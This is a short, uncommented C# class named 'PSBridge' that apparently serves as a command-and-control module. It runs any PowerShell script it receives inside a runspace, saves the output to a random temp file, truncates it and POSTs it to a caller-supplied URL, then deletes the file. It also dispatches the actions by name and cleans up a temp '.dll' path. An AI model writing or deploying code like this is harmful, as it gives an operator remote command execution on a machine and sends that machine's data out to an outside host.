using System;
using System.IO;
using System.Net.Http;
using System.Management.Automation;
using System.Management.Automation.Runspaces;

public class PSBridge
{
    static Runspace rs;
    static readonly HttpClient Http = new HttpClient();
    static string dllPath;

    static string TempName(string ext)
    {
        string hex = Guid.NewGuid().ToString("N").Substring(0, 8).ToUpperInvariant();
        return Path.Combine(Path.GetTempPath(), "psb_" + hex + ext);
    }

    public static void ps_start()
    {
        dllPath = TempName(".dll");
        if (rs == null) { rs = RunspaceFactory.CreateRunspace(); rs.Open(); }
    }

    public static void ps_exec(string command, string resultUrl)
    {
        string outPath = TempName(".out");
        using (PowerShell ps = PowerShell.Create())
        {
            ps.Runspace = rs;
            ps.AddScript(command);
            var results = ps.Invoke();
            using (var w = new StreamWriter(outPath))
                foreach (var r in results) w.WriteLine(r.ToString());
        }
        byte[] data = File.ReadAllBytes(outPath);
        if (data.Length > 240 * 1024) Array.Resize(ref data, 240 * 1024);
        Http.PostAsync(resultUrl, new ByteArrayContent(data)).Wait();
        try { File.Delete(outPath); } catch { }
    }

    public static void ps_stop()
    {
        if (rs != null) { rs.Close(); rs.Dispose(); rs = null; }
        try { if (dllPath != null) File.Delete(dllPath); } catch { }
    }

    public static void Dispatch(string name, string arg, string url)
    {
        if (name == "ps_start") ps_start();
        else if (name == "ps_exec") ps_exec(arg, url);
        else if (name == "ps_stop") ps_stop();
    }
}
